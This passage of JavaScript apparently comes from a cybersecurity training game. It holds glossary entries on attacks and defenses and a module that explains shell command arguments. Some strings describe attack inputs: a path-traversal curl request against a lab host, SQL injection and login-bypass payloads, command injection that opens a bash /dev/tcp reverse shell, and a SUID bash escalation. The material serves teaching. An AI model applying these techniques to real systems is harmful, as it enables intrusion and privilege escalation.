  l("ransomware", "It walks through all files it can write to, including shared folders on servers, encrypts them and leaves a note. Many gangs also copy the data first and threaten to publish it.", [["sudo isolate ws07", "first: cut off the source"], ["sha256sum -c SHA256SUMS", "then: which backup is intact?"], ["sudo cp /backup/DAY/* /srv/share/", "last: restore"]], "The newest backup may already contain locked files. Check it before you restore.");
  l("phishing", 'The message creates pressure ("your account will be closed today") and leads to a page that looks real. What you type there goes to the attacker. Check the real address of the link, not its text.', [], "If you are unsure, do not use the link. Open the site the way you always do.");
  l("social-engineering", "It uses normal human habits: helping, obeying the boss, fearing trouble. The answer is a fixed procedure, such as calling back on a known number, that also applies to the boss.");
  l("sniffing", "A network card can hand over every packet it sees. On open Wi-Fi, or after ARP spoofing, those include the packets of others. Plain HTTP, FTP and Telnet can then be read like a postcard.", [["sudo tcpdump -n -A -c 5 port 80", "read live web traffic"], ["tcpdump -n -A -r cafe.pcap port 80 | grep pass=", "find a password in a capture"]], "Use HTTPS and SSH. Then what is captured is only noise.");
  l("mitm", "The attacker first gets into the path, for example by ARP spoofing or with a false Wi-Fi network. Then they pass everything on so nothing seems wrong. TLS defeats this, because they cannot show the right certificate.", [["traceroute portal.tayri.lab", "an extra hop at the start?"], ["ip neigh", "two addresses with the same MAC?"]], "Never click away a certificate warning on a network you do not know.");
  l("spoofing", "Many old protocols simply believe what a message says about its sender. ARP, UDP packets and email are easy to fake. Cryptographic proof, such as certificates and signatures, is the way out.", [["ip neigh", "who claims to be whom on my network?"]]);
  l("ddos", "Either the line is filled with traffic, or the server is kept busy with half-open connections or expensive requests. Because it comes from thousands of machines, blocking single addresses does not help, so large providers filter it.", [], "In a SYN flood the last step of the handshake never comes, and the server keeps waiting.");
  l("red-team", "It works like a real attacker, with a goal and as quietly as possible, and tests whether the defenders notice. A penetration test looks for many weaknesses. A red team tests the whole response.");
  l("blue-team", "Before an attack it hardens systems and sets up logging. During one it detects, blocks and cleans up. Afterwards it learns from what happened. In live defense mode that is you.");
  l("soc", "Alerts come in, and an analyst decides for each: harmless, or worth a closer look? Real ones become an incident and go to the people who respond. Your analyst account and the Alerts and Log Search windows are a small SOC.");
  l("siem", "Each machine sends its log lines to one place. There they are cut into fields, such as source, type, user and ip, so you can filter and count them. Rules run all the time and raise an alert when a pattern appears.", [], "In Log Search, type:ssh_fail | count by ip > 5 in 60s means: take failed logins, group them by address, and show addresses with more than five in a minute.");
  l("alert", "It names the rule, the machine, the address and how serious it is. Work through it with questions: is it true, what happened before and after, did it succeed, and what else did that address do?", [['sudo grep "Accepted" /var/log/auth.log', "did the guessing succeed?"]]);
  l("detection-rule", "It has a filter (which events), a threshold (how many) and a time window (how fast). A low threshold catches more and also raises more false alarms. A high one lets slow attackers through.", [], "Attackers who know the limit stay just below it. Do not rely on one rule.");
  l("false-positive", "A colleague who mistypes a password three times looks a bit like an attacker. The usual fix is to make the rule more precise, not to switch it off. The opposite, a missed attack, is a false negative.");
  l("severity", 'It combines how likely an event is a real attack and how much damage it could do. "Port scan" is low because it happens all day. "A normal user became root" is critical.');
  l("triage", "The word comes from hospitals: treat the most urgent first, not the first in line. Ask what is happening right now, what is at stake, and what can wait.");
  l("incident", "Not every event is one. A failed login is an event, while a stranger logged in with a stolen password is an incident. From then on you keep notes with exact times.");
  l("incident-response", "The order matters. If you clean up before you understand, you miss a backdoor. If you study for too long, the damage grows. So contain first, then investigate, then remove everything at once, and then restore.", [["sudo isolate ws07", "contain"], ["sudo ss -tnp", "investigate"], ["labcheck", "in fix-it missions: is everything gone?"]]);
  l("breach", 'The question is not only "did they get in?" but also "what did they reach?" In the logs you look for the first successful login from an address that does not belong, and follow it from there.', [["last", "recent logins"], ['sudo grep "Accepted" /var/log/auth.log', "successful logins and where they came from"]], "When personal data is involved, the law often sets a deadline for reporting it.");
  l("containment", "You take away the attacker's room to move: cut the machine off, block the address or lock the account. You do not switch the machine off, because its memory holds evidence that is lost without power.", [["sudo isolate ws07", "cut off a machine"], ["sudo ufw insert 1 deny from 203.0.113.66", "block an address"], ["sudo usermod -L deploy", "lock a password"]]);
  l("forensics", "You make copies and work on those, note the hash of each copy, and write down every step. That way someone else can repeat your work and trust the result.", [["sha256sum capture.pcap", "prove later that the file was not changed"], ["find /tmp -mmin -30", "which files changed in the last half hour?"]]);
  l("timeline", "You collect times from all sources, such as logs, files and captures, and sort them. Gaps are interesting: what happened between the login at 10:01 and the new account at 10:04?", [['sudo grep "sshd" /var/log/auth.log', "login events in order"]], "Clocks on different machines can differ. Check that before you compare.");
  l("ioc", "Teams share lists of them: addresses, file hashes and domain names seen in earlier attacks. You search your own logs for each. Addresses change quickly, while ways of working change slowly.", [["sudo grep 203.0.113.66 /var/log/auth.log", "was this address here?"], ["sha256sum suspicious.bin", "a file hash to compare"]]);
  l("threat-hunting", 'You start with a suspicion, such as "someone may have guessed an SSH password", think about what that would leave in the logs, and go and look. If you find nothing, you have learned what normal looks like.', [['sudo grep "Accepted" /var/log/auth.log', "logins that worked"], ["sudo ss -tnp", "connections nobody can explain"]]);
  l("firewall", "For each new connection it looks at who is calling, which port they want and in which direction, and goes through its rules from the top. The first one that fits decides. Replies to connections that were allowed get through by themselves.", [["sudo ufw status numbered", "read the rules"], ["sudo ufw allow from 10.10.14.0/24 to any port 22", "let one network in"], ["nmap web01", "check from outside what is really open"]], "It does not look at what is said over an allowed port. A hole in your website stays a hole.");
  l("rule-order", "A firewall stops reading at the first rule that fits. If rule 2 allows everybody and rule 5 forbids one network, rule 5 is never reached. Put exact rules above general ones.", [["sudo ufw status numbered", "see the order"], ["sudo ufw insert 1 deny from 203.0.113.66", "put a rule on top"], ["sudo ufw delete 2", "remove the one that is too wide"]], "Numbers shift after you delete a rule. List them again before you delete the next.");
  l("default-deny", 'You turn the question round. Not "what should I block?" but "what do I need?" Everything else, including things you never thought of, stays closed.', [["sudo ufw default deny incoming", "close by default"], ["sudo ufw allow 22", "open what is needed"], ["sudo ufw enable", "then switch it on"]], "Allow SSH before you enable it. Otherwise you lock yourself out.");
  l("ids", "Some compare traffic with a list of known attacks. Others learn what is normal and report what is not. An IPS stands in the path, so it can stop a packet, but a wrong decision also stops real users.");
  l("fail2ban", "It follows a log and counts failures for each address. maxretry sets how many are allowed, findtime within which period, and bantime how long the ban lasts. At the limit it adds a firewall rule against that address.", [["sudo cat /etc/fail2ban/jail.local", "its settings"], ["sudo systemctl enable --now fail2ban", "start it, also after a reboot"], ["sudo fail2ban-client status sshd", "who is banned?"]], "Attackers with many addresses try only a few passwords from each. Turning off password logins solves the problem at its root.");
  l("hardening", 'Go through a machine with three questions: what runs here that is not needed, who can reach the rest, and who has more rights than necessary? Each "not needed" is something you switch off.', [["ss -tulpn", "what is listening?"], ["sudo ufw status", "who can reach it?"], ["sudo cat /etc/ssh/sshd_config", "who may log in, and how?"]], "Test after each change, and keep one session open while you change SSH.");
  l("attack-surface", "You measure it from outside, because that is where the attacker stands. Every port, page and account you remove is one you no longer have to protect or update.", [["nmap -p- web01", "every port, seen from outside"], ["ss -tulpn", "and from inside"]]);
  l("least-privilege", "Start with nothing and add what is needed. A backup program needs to read files, not to be root. A web server needs one database, not all of them. If it is broken into, the attacker gets only that much.", [["sudo -l", "does this user need all of this?"], ["sudo ufw allow from 10.10.10.20 to any port 5432", "one machine instead of everybody"]], "Rights pile up over the years. Review them now and then.");
  l("defense-in-depth", "Assume each layer will fail some day. A guessed password is stopped by a second factor, a break-in on a web server by a separate network, and ransomware by an offline backup.");
  l("patch", "After an update is released, attackers compare the old and new versions to find the hole. From that moment, machines without it are easy targets, so speed counts.", [["nmap -sV web01", "which version is running?"]], "Test on one machine first, and restart the service so that the new version is really used.");
  l("mfa", "After the password, the site asks for something from a device you own. A thief with only the password stops there. Hardware keys also resist phishing, because they check the address of the site.", [], "Never approve a login request that you did not start yourself.");
  l("sshd-config", 'Each line is a setting and a value. The two that matter most are "PermitRootLogin no", so attackers must also guess a user name, and "PasswordAuthentication no", so there is no password to guess at all.', [["sudo cat /etc/ssh/sshd_config", "read the settings"], ["sudo sed -i 's/^PasswordAuthentication yes/PasswordAuthentication no/' /etc/ssh/sshd_config", "keys only"], ["sudo systemctl restart ssh", "make it count"]], "Make sure your key works before you turn passwords off. Otherwise you lock yourself out.");
  l("honeypot", "It looks like a normal, slightly neglected machine and logs everything. It gives very few false alarms and shows you which methods attackers use.", [], "Keep it apart from real systems, or it becomes a way in.");
  l("backup", "A good rule is 3-2-1: three copies, on two kinds of storage, with one somewhere else. Keep fingerprints of the files, so you can check later that a copy is intact.", [["sha256sum -c SHA256SUMS", "is this backup intact?"], ["ls /backup", "which days are there?"]], "A backup you have never restored is only a hope. Practise it.");
  l("encryption", "A public, well-tested method such as AES mixes your data with a secret key. The method can be known to everybody. Only the key has to stay secret.", [["openssl enc -aes-256-cbc -pbkdf2 -a -in report.txt -out report.enc", "lock a file with a passphrase"]], "Never invent your own method. And if you lose the key, the data is gone for you too.");
  l("decryption", 'The same method runs the other way, with the matching key. With a wrong key you get an error or noise, never "almost right".', [["openssl enc -d -aes-256-cbc -pbkdf2 -a -in vault.enc", "-d means decrypt; use the same options as for encrypting"]]);
  l("encoding", "It swaps each piece of data for another symbol using a public table. Computers need this to send pictures by email, or special characters in a web address.", [["echo hello | base64", "there"], ["echo aGVsbG8K | base64 -d", "and back, without any key"]], "If something looks scrambled, try decoding it first. People often mistake base64 for encryption.");
  l("plaintext", "Data can be readable in two places: while travelling (HTTP, FTP, Telnet) and while stored (a file with passwords). Encryption is needed for both.", [["sudo tcpdump -n -A -c 5 port 80", "read it as it travels"], ['curl "http://shop.tayri.lab/download?file=../config.php"', "or where it is stored"]]);
  l("symmetric", "Both sides hold the same key, like two copies of one house key. AES works on blocks of 16 bytes and is built into modern processors. Because a key is hard to hand over safely, public-key methods are often used to agree on it first.", [["openssl enc -aes-256-cbc -pbkdf2 -a -in secret.txt -out secret.enc", "the passphrase becomes the key"]]);
  l("public-key", "The two keys belong together mathematically, but the private one cannot be worked out from the public one. What is locked with the public key can be opened only with the private key. What is signed with the private key can be checked with the public one.", [["ls -l ~/.ssh", "your private key should be -rw-------"]], "Send people your .pub file. If the private one ever leaves your machine, make a new pair.");
  l("ssh-key", "The server keeps your public key in ~/.ssh/authorized_keys. When you log in, your machine signs a fresh message with the private key, and the server checks the signature. The private key itself is never sent.", [["ssh -i backup_key backup@files01", "log in with a key"], ["chmod 600 backup_key", "SSH refuses a key that others can read"], ["cat ~/.ssh/authorized_keys", "which keys may log in here?"]], "A strange line in authorized_keys is a backdoor. It keeps working after a password change.");
  l("hash", "The function chews through the data and always ends with the same length. A tiny change gives a completely different result. Two different inputs with the same hash exist in theory, but with a good function nobody can find them.", [["sha256sum report.txt", "the fingerprint of a file"], ["echo hello | md5sum", "same input, always the same hash"]], "Hashing is not encryption. There is no key and no way back, only guessing.");
  l("md5", "It gives 32 hexadecimal digits. People can now make two different files with the same MD5, so it no longer proves that a file is genuine.", [["hashid 5f4dcc3b5aa765d61d8327deb882cf99", "recognise it by its length"], ["john --format=raw-md5 --wordlist=/usr/share/wordlists/common.txt h.txt", "why it is bad for passwords"]]);
  l("sha256", "It gives 64 hexadecimal digits. You meet it on download pages, in backups and inside HTTPS certificates.", [["sha256sum update.bin", "compare with the number on the website"]], "Being fast is good for files and bad for passwords.");
  l("bcrypt", "It repeats its work many times, and you choose how many. That costs you a fraction of a second per login and costs an attacker years. It also adds a salt by itself. Its hashes start with $2.");
  l("salt", "It is not secret and is stored next to the hash. Without it, one ready-made table of hashes would crack everybody at once. With it, each password has to be attacked separately.");
  l("integrity", "You make a fingerprint while you know the data is good, and compare later. A match means not one bit has changed.", [["sha256sum -c SHA256SUMS", "OK or FAILED for each file"]], "A hash shows that something changed, not who changed it. For that you need a signature.");
  l("signature", "The maker hashes the file and signs that hash with their private key. You check it with their public key. If the file or the signature was changed, the check fails.", [], "It proves who signed it, not that the software is harmless.");
  l("tls", "The server shows its certificate, both sides agree on a fresh key, and then everything is encrypted with it. The key is thrown away afterwards, so a recording made today cannot be opened later.", [["tshark -r cafe.pcap -Y 'tls.handshake.extensions_server_name' -T fields -e tls.handshake.extensions_server_name", "the site name is sent before the encryption starts"]]);
  l("certificate", "It contains the domain name, a public key and an end date, signed by an authority. Your browser has a list of authorities it trusts and checks the signature, the name and the date.", [], "A valid certificate says you reached that domain. A false shop can have a valid one for its own name.");

  // src/glossary/explain.js
  var isNum = (s2) => /^\d+$/.test(s2);
  var file = (s2) => /^[A-Z-]+$/.test(s2) ? `put your own value here instead of ${s2}` : /\*/.test(s2) ? "every file whose name fits; the * stands for any text" : "the file to use";
  var machine = (s2) => /\/\d+$/.test(s2) ? `the range of addresses to check: all of ${s2}` : "the machine to talk to, by name or address";
  var url = (s2) => {
    if (/UNION SELECT/i.test(s2)) return "the page to open, with SQL hidden in the category. The ' ends the text the app expected, UNION SELECT adds rows from the users table, and -- - turns whatever follows into a comment";
    if (/'$/.test(s2)) return "the page to open. The extra ' at the end breaks the database query, which makes the app show an error";
    if (/\.\.\//.test(s2)) return "the page to open. Each ../ in the file name climbs one folder up, out of the folder you were meant to stay in";
    if (/\?/.test(s2)) return "the page to open. Everything after the ? is input for the page";
    if (/localhost|127\.0\.0\.1/.test(s2)) return "the page to open, on this machine itself";
    return "the page to open";
  };
  var form = (s2) => {
    if (/\/dev\/tcp\//.test(s2)) return "the form data. After the ; comes a second command: bash connects to your address and port and hands over its input and output, which gives you a shell";
    if (/;/.test(s2)) return "the form data. The ; ends the ping command, so the server runs what follows it as a second command";
    if (/' -- -/.test(s2)) return "the form data to send. The ' ends the user name inside the query, and -- - turns the password check into a comment";
    return "the form data to send, as name=value pairs joined by &";
  };
  var FILTERS = [
    [/tcp\[tcpflags\]\s*==\s*\(tcp-syn\|tcp-ack\)/, () => 'SYN-ACK packets, the "yes" of an open port'],
    [/tcp\[tcpflags\]\s*==\s*tcp-syn/, () => "SYN packets, the ones that start a connection"],
    [/not dst net (\S+)/, (m2) => `not going to ${m2[1]}`],
    [/src host (\S+)/, (m2) => `sent by ${m2[1]}`],
    [/dst host (\S+)/, (m2) => `going to ${m2[1]}`],
    [/src port (\S+)/, (m2) => `coming from port ${m2[1]}`],
    [/dst port (\S+)/, (m2) => `going to port ${m2[1]}`],
    [/(?<!src |dst )host (\S+)/, (m2) => `to or from ${m2[1]}`],
    [/(?<!src |dst )port (\S+)/, (m2) => `to or from port ${m2[1]}`],
    [/^arp$/, () => "ARP messages"]
  ];
  var filter = (s2) => {
    const hit = FILTERS.filter(([re]) => re.test(s2)).map(([re, f2]) => f2(s2.match(re)));
    return hit.length ? `the filter. Show only packets that are: ${hit.join("; ")}` : "the filter: which packets to show";
  };
  var FIELDS = [
    [/dns\.flags\.response == 0/, "DNS questions, not the answers"],
    [/dns\.qry\.name contains "?(\w+)/, "names that contain that word"],
    [/ip\.src ==/, "sent by that address"],
    [/http\.request/, "web requests"],
    [/^dns$/, "DNS messages"],
    [/tls\.handshake\.extensions_server_name/, "the start of encrypted connections, where the site name is still readable"]
  ];
  var show = (s2) => {
    const hit = FIELDS.filter(([re]) => re.test(s2)).map((x) => x[1]);
    return `show only packets that match${hit.length ? ": " + hit.join("; ") : " this filter"}. && means both must be true`.replace(/\. && means.*/, /&&/.test(s2) ? "$&" : "");
  };
  var COLUMN = { "ip.src": "who sent it", "dns.qry.name": "the name that was asked for", "http.request.method": "what kind of request it was, such as GET", "http.request.uri": "which page or file was asked for", "tls.handshake.extensions_server_name": "the name of the site" };
  var awkProg = (s2) => {
    const cols = [...s2.matchAll(/print ([^}]+)/g)].flatMap((m2) => m2[1].split(",").map((c3) => c3.trim() === "$NF" ? "the last column" : `column ${c3.trim().slice(1)}`));
    const cond = s2.match(/\$(\d+) == (\S+)/);
    return `the instruction: ${cond ? `on lines where column ${cond[1]} is ${cond[2]}, ` : "on every line, "}print ${cols.join(" and ")}`;
  };
  var sedProg = (s2) => {
    let m2 = s2.match(/^s\/(\^?)(.*)\/(.*)\/(g?)$/);
    if (m2) return `the edit: find "${m2[2]}"${m2[1] ? " at the start of a line (that is what ^ means)" : ""} and replace it with "${m2[3]}"`;
    m2 = s2.match(/^\/(.*)\/d$/);
    return m2 ? `the edit: delete every line that contains "${m2[1]}"` : "the edit to make";
  };
  var login = (s2) => {
    const [u, h2] = s2.split("@");
    return h2 ? `log in to ${h2} as the user ${u}` : `the machine to log in to`;
  };
  var mode = (s2) => {
    if (s2 === "4755") return "the new permissions. The 4 in front is the SUID bit, so the program runs as its owner; 755 lets everybody run it and only the owner change it";
    if (/^\d{3}$/.test(s2)) {
      const w = (n) => ({ 7: "read, write and run", 6: "read and write", 5: "read and run", 4: "only read", 0: "do nothing" })[n] || n;
      return `the new permissions: the owner can ${w(s2[0])}, the group can ${w(s2[1])}, everybody else can ${w(s2[2])}`;
    }
    return `the change to make: ${s2.replace(/^o/, "others ").replace(/^u/, "owner ").replace(/^g/, "group ").replace("+", "gain ").replace("-", "lose ").replace(/x$/, "the right to run it").replace(/w$/, "the right to change it").replace(/r$/, "the right to read it")}`;
  };
  var wordlist = "the list of guesses to try, one per line";
  var passHash = "the file with the hashes to crack";
  var DO = { restart: "stop it and start it again, so that it reads its new settings", start: "start it now", stop: "stop it now", status: "show whether it is running", enable: "start it by itself after every reboot" };
  var SPEC = {
    ls: { o: { "-l": "long list: permissions, owner, size and date", "-a": "all files, including hidden ones that start with a dot" }, a: "the folder to look in" },
    cd: { a: (s2) => s2 === ".." ? "the folder above this one" : s2 === "~" ? "your home folder" : "the folder to go to" },
    cat: { o: { "-n": "number the lines" }, a: file },
    less: { a: file },
    more: { a: file },
    file: { a: file },
    stat: { a: file },
    strings: { a: file },
    touch: { a: "the file to create" },
    nano: { a: "the file to edit" },
    vim: { a: "the file to edit" },
    vi: { a: "the file to edit" },
    edit: { a: "the file to edit" },
    diff: { a: (s2, i) => i ? "the second file" : "the first file" },
    mkdir: { a: "the name of the new folder" },
    rmdir: { a: "the empty folder to delete" },
    rm: { o: { "-r": "the folder and everything inside it" }, a: (s2) => /\*/.test(s2) ? "what to delete; the * stands for any text, so check with ls first" : "what to delete" },
    cp: { a: (s2, i) => (i ? "where to put the copy" : "what to copy") + (/\*/.test(s2) ? "; the * means every file in that folder" : "") },
    mv: { a: (s2, i) => i ? "the new name or place" : "what to move" },
    find: { o: { "-name": ["look for this file name; * stands for any text"], "-perm": [(s2) => s2 === "-4000" ? "only files with the SUID bit set" : "only files with these permissions"], "-mmin": ["changed less than this many minutes ago"], "-maxdepth": [(s2) => s2 === "0" ? "do not go into any folders, so the command runs just once" : `go at most ${s2} folders deep`], "-exec": "run the following program on what was found", "-p": "keep the rights bash was started with (root), instead of dropping them", "\\;": "marks the end of the -exec command. The \\ stops the shell from using the ; itself" }, a: (s2) => s2 === "/" ? "search the whole system" : s2 === "." ? "start in the current folder" : /bash$/.test(s2) ? "the program to run: a shell" : "where to search" },
    chmod: { a: (s2, i) => i ? "the file to change" : mode(s2) },
    chown: { a: (s2, i) => i ? "the file to change" : "the new owner" },
    grep: { o: { "-i": "ignore the difference between capitals and small letters", "-v": "keep the lines that do not match", "-c": "only count the matching lines", "-r": "search every file in the folder", "-E": 'extended patterns, where | means "or"', "-o": "print only the piece that matches, not the whole line" }, a: (s2, i) => i ? "where to look" : /\[0-9\.\]\*/.test(s2) ? 'the pattern: the word "from" and the address after it. [0-9.]* means any run of digits and dots' : `the text to look for: ${s2.trim()}` },
    egrep: { a: (s2, i) => i ? "where to look" : 'the pattern to look for; | means "or"' },
    awk: { o: { "-F:": "columns are separated by : instead of spaces" }, a: (s2, i) => i ? "the file to read" : awkProg(s2) },
    sed: { o: { "-i": "change the file itself instead of only printing the result" }, a: (s2, i) => i ? "the file to change" : sedProg(s2) },
    sort: { o: { "-rn": "as numbers, highest first (-r reverse, -n numeric)", "-n": "as numbers", "-r": "in reverse order", "-u": "drop repeats, so each line appears once" }, a: file },
    uniq: { o: { "-c": "put a count in front of each line" }, a: file },
    cut: { o: { "-d.": "split each line at the dots", "-d:": "split each line at the colons", "-f1": "keep the first piece", "-f1-4": "keep pieces 1 to 4: the address without the port" }, a: file },
    tr: { o: { "-d": ["remove this character everywhere; \\n is the end of a line"] }, a: (s2, i) => i ? "what to change them into" : "the characters to change" },
    wc: { o: { "-l": "count only the lines" }, a: file },
    head: { o: { "-n": ["how many lines"] }, a: file },
    tail: { o: { "-f": "keep watching, and show new lines as they arrive", "-n": ["how many lines"] }, a: file },
    xxd: { o: { "-r": "the other way round: turn hex back into data", "-p": "plain hex, without line numbers", "-l": ["stop after this many bytes"] }, a: file },
    hexdump: { a: file },
    tee: { o: { "-a": "add to the end instead of replacing the file" }, a: "the file to write" },
    echo: { a: (s2) => /chmod 4755/.test(s2) ? "the line of text to write: copy bash, then set the SUID bit on the copy" : "the text to print" },
    printf: { a: "the text to print; \\n starts a new line" },
    id: { a: "the user to look up" },
    groups: { a: "the user to look up" },
    sudo: { o: { "-l": "list what you may run with sudo, instead of running something" } },
    su: { o: { "-": "start in their home folder, as if they had just logged in" }, a: "the user to become" },
    passwd: { a: "whose password to change" },
    usermod: { o: { "-L": "lock the password", "-U": "unlock the password", "-s": ["the shell this user gets"] }, a: "the account to change" },
    useradd: { a: "the name of the new account" },
    adduser: { a: "the name of the new account" },
    userdel: { o: { "-r": "remove their home folder as well" }, a: "the account to delete" },
    deluser: { a: "the account to delete" },
    ps: { a: "aux: everybody's processes, with their owner and how busy they are" },
    kill: { a: "the number (PID) of the process to stop" },
    killall: { a: "the name of the program to stop" },
    pkill: { o: { "-u": ["stop everything this user is running"], "-f": ["match this text anywhere in the full command, not only in the program name"] }, a: "the name of the program to stop" },
    ss: { o: { "-tulpn": "five options at once: t TCP, u UDP, l listening, p the program, n numbers instead of names", "-tnp": "t TCP connections, n numbers instead of names, p the program that owns each one" } },
    netstat: { o: { "-tulpn": "t TCP, u UDP, l listening, p the program, n numbers" } },
    systemctl: { o: { ...DO, "--now": "and also start it right now" }, a: "the service" },
    service: { o: DO, a: "the service" },
    journalctl: { o: { "-u": ["only this service"], "-n": ["how many of the latest lines"] } },
    crontab: { o: { "-u": ["whose jobs to look at"], "-l": "list the jobs", "-r": "remove all the jobs" } },
    uname: { o: { "-a": "everything it knows" } },
    export: { a: "the name and the value" },
    type: { a: "the command to look up" },
    which: { a: "the program to look for" },
    bash: { a: "the script to run", o: { "-p": "keep the borrowed rights (from SUID) instead of dropping them" } },
    sh: { a: "the script to run" },
    dash: { a: "the script to run" },
    ip: { o: {
      addr: "work with the addresses of this machine",
      a: "short for addr: the addresses of this machine",
      route: "work with the routing table",
      r: "short for route: the routing table",
      neigh: "work with the neighbour list: which MAC address belongs to which IP address",
      link: "work with the network cards themselves",
      set: ["the network card to change"],
      up: "switch it on",
      down: "switch it off",
      add: "add this",
      del: "remove this",
      replace: "set this, and overwrite what was there",
      get: ["ask which way a packet to this address would go"],
      default: "for every address that no other line covers",
      via: ["hand the packets to this router"],
      dev: ["on this network card"],
      lladdr: ["the MAC address that belongs to it"],
      nud: ["permanent: never ask again and never accept a different answer"]
    }, a: (s2) => /\/\d+$/.test(s2) ? "the address or network, with its prefix" : "the address" },
    arp: { o: { "-a": "show the whole list" } },
    ipcalc: { a: "the address and prefix to work out" },
    getent: { o: { hosts: "look in the list of machine names: /etc/hosts first, then DNS" }, a: "the name to look up" },
    ping: { o: { "-c": [(s2) => `send ${s2} ${s2 === "1" ? "question" : "questions"}, then stop`] }, a: machine },
    traceroute: { a: "the machine you want to reach" },
    tracepath: { a: "the machine you want to reach" },
    mtr: { a: "the machine you want to reach" },
    dig: { o: { "+short": "print only the answer", "-x": ["go backwards: from this address to its name"] }, a: (s2) => s2[0] === "@" ? "the DNS server to ask, instead of your usual one" : { AXFR: "the record type: a full copy of the zone", MX: "the record type: mail servers", NS: "the record type: the name servers in charge", TXT: "the record type: free text", A: "the record type: the address" }[s2] || "the name to look up" },
    nslookup: { a: "the name to look up" },
    host: { a: "the name to look up" },
    whois: { a: "the domain to look up" },
    curl: { o: { "-i": "show the headers of the answer too", "-s": "silent: no progress bar", "-d": [form], "--data-urlencode": [form], "-b": ["send this cookie along, so the site knows who you are"], "-H": ["add this header"], "-L": "follow redirects", "-o": ["save the page in this file"] }, a: url },
    wget: { a: "the file to download" },
    ssh: { o: { "-i": ["log in with this key instead of a password"] }, a: (s2, i) => i ? "a command to run there, instead of opening a shell" : login(s2) },
    scp: { o: { "-i": ["log in with this key instead of a password"] }, a: (s2, i) => i ? "where to put it; . means the current folder" : "what to copy, and from which machine" },
    nc: { o: { "-lvnp": [(s2) => `wait for a connection on port ${s2} (l listen, v say what happens, n no names, p the port)`], "-zv": "z only knock, send nothing; v say what happened" }, a: (s2) => isNum(s2) || s2 === "PORT" ? "the port to knock on" : "the machine to connect to" },
    tcpdump: { o: { "-n": "show addresses and ports as numbers", "-A": "print the text inside each packet", "-c": [(s2) => `stop after ${s2} packets`], "-r": ["read this capture file instead of the live network"], "-w": ["save the packets in this file"], "-ttt": "show the time since the previous packet" }, rest: filter },
    tshark: { o: { "-r": ["the capture file to read"], "-q": "only the summary, not every packet", "-z": [(s2) => s2.startsWith("conv") ? "the summary to make: who talked to whom, and how much" : "follow one conversation and print it as text"], "-Y": [show], "-T": ["fields: print columns you choose"], "-e": [(s2) => `a column to print: ${COLUMN[s2] || s2}`] } },
    python3: { o: { "-m": ["run a module that comes with Python. http.server is a small web server"] }, a: "the port to listen on" },
    python: { o: { "-m": ["run a module that comes with Python. http.server is a small web server"] }, a: "the port to listen on" },
    nmap: { o: { "-sn": "only find out which machines are on; do not look at ports", "-sV": "ask each open port which software and version it runs", "-p-": "all 65535 ports instead of only the common ones", "-p": [(s2) => `only ${/,/.test(s2) ? "ports" : "port"} ${s2.replace(/,/g, " and ")}`], "-sS": "half-open scan: send a SYN and never finish the handshake", "-T2": "slower and quieter", "-T4": "faster and louder" }, a: (s2) => /\/\d+$/.test(s2) ? machine(s2) : "the machine to scan" },
    gobuster: { o: { dir: "look for folders and pages", "-u": ["the website to search"], "-w": [wordlist] } },
    hydra: { o: { "-l": ["the one user name to try"], "-P": [wordlist] }, a: "which login to attack: the protocol, then the machine" },
    john: { o: { "--format=raw-md5": "the hashes are plain MD5" }, a: (s2) => s2.startsWith("--wordlist=") ? wordlist : s2 === "--show" ? "show passwords that are already cracked" : passHash },
    hashcat: { o: { "-m": [(s2) => s2 === "0" ? "hash type 0, which is MD5" : `hash type ${s2}`], "-a": ["attack mode 0: try every line of a wordlist"] }, a: (s2, i) => i ? wordlist : passHash },
    hashid: { a: "the hash to identify" },
    submit: { a: "the flag you found" },
    answer: { a: "your answer" },
    ufw: { o: {
      status: "show whether it is on, and its rules",
      numbered: "with a number in front of each rule",
      enable: "switch the firewall on",
      default: "what to do with traffic that no rule mentions",
      incoming: "for connections coming in to this machine",
      routed: "for traffic passing through this machine to others",
      route: "a rule for traffic passing through, not for this machine itself",
      insert: ["put the rule at this place in the list"],
      delete: "remove a rule",
      allow: (s2, all) => all.includes("delete") ? "the one that lets in" : "let it in",
      deny: "block it without answering",
      from: [(s2) => s2 === "any" ? "whoever sends it" : `only if it comes from ${s2}`],
      to: [(s2) => s2 === "any" ? "to any address" : `only if it goes to ${s2}`],
      port: [(s2) => `on port ${s2}`]
    }, a: (s2, i, all) => all[all.indexOf(s2) - 1] === "delete" ? "the number of the rule to remove" : `port ${s2}` },
    "fail2ban-client": { o: { status: "show how many it has caught" }, a: "the jail (set of rules) to look at: the one for SSH" },
    isolate: { a: "the machine to cut off" },
    base64: { o: { "-d": "decode: turn it back into readable text" }, a: file },
    md5sum: { a: file },
    sha1sum: { a: file },
    sha256sum: { o: { "-c": "check files against a list of known fingerprints" }, a: "the file, or the list to check" },
    sha512sum: { a: file },
    openssl: { o: { enc: "encrypt or decrypt a file", "-d": "decrypt. Without it, the file is encrypted", "-aes-256-cbc": "the method: AES with a 256-bit key", "-pbkdf2": "turn the passphrase into a key in a slow way, so that guessing takes long", "-a": "write the result as base64 text", "-in": ["the file to read"], "-out": ["the file to write"], "-pass": ["the passphrase to use. pass: means that it follows right here"], rand: "make random data", "-hex": "as hexadecimal" }, a: (s2) => isNum(s2) ? "how many bytes" : file(s2) },
    man: { a: "the command to read about" }
  };
  SPEC.ncat = SPEC.netcat = SPEC.nc;
  SPEC.for = { rest: (s2) => {
    const m2 = s2.match(/^(\w+) in (.+)/);
    return m2 ? `repeat what follows with ${m2[1]} set to each of these in turn: ${m2[2]}` : "repeat what follows";
  } };
  var WORDS = { do: "the part to repeat starts here", done: "the part to repeat ends here" };
  function words(line) {
    const out = [];
    const re = /\s*(?:(\d?>>?\s*\/dev\/null)|(\|\||&&|>>|[|;>])|((?:"[^"]*"|'[^']*'|\\.|[^\s"'\\|;>])+))/gy;
    for (let m2; m2 = re.exec(line); ) {
      if (m2[0] === "") break;
      out.push(m2[1] ? { op: "null", raw: m2[1] } : m2[2] ? { op: m2[2], raw: m2[2] } : { raw: m2[3], v: m2[3].startsWith("\\") ? m2[3] : m2[3].replace(/^(["'])([\s\S]*)\1$/, "$2").replace(/"([^"]*)"$/, "$1") });
    }
    return out;
  }
  var OPS = { "|": "pass the result on to the next command", "&&": "if that worked, go on with", ";": "then", null: "hide error messages" };
  var say = (t2, ...x) => typeof t2 === "function" ? t2(...x) : t2;
  function explain(line, about = () => "") {
    const w = words(line), out = [];
    let i = 0;
    const push = (part, means) => out.push({ part, means });
    while (i < w.length) {
      if (w[i].op) {
        const o = w[i++];
        if (o.op === ">" || o.op === ">>") push(`${o.raw} ${w[i]?.raw || ""}`, `save the result in this file, ${o.op === ">" ? "replacing what was in it" : "added to the end"}`), i++;
        else push(o.raw, OPS[o.op] || "");
        continue;
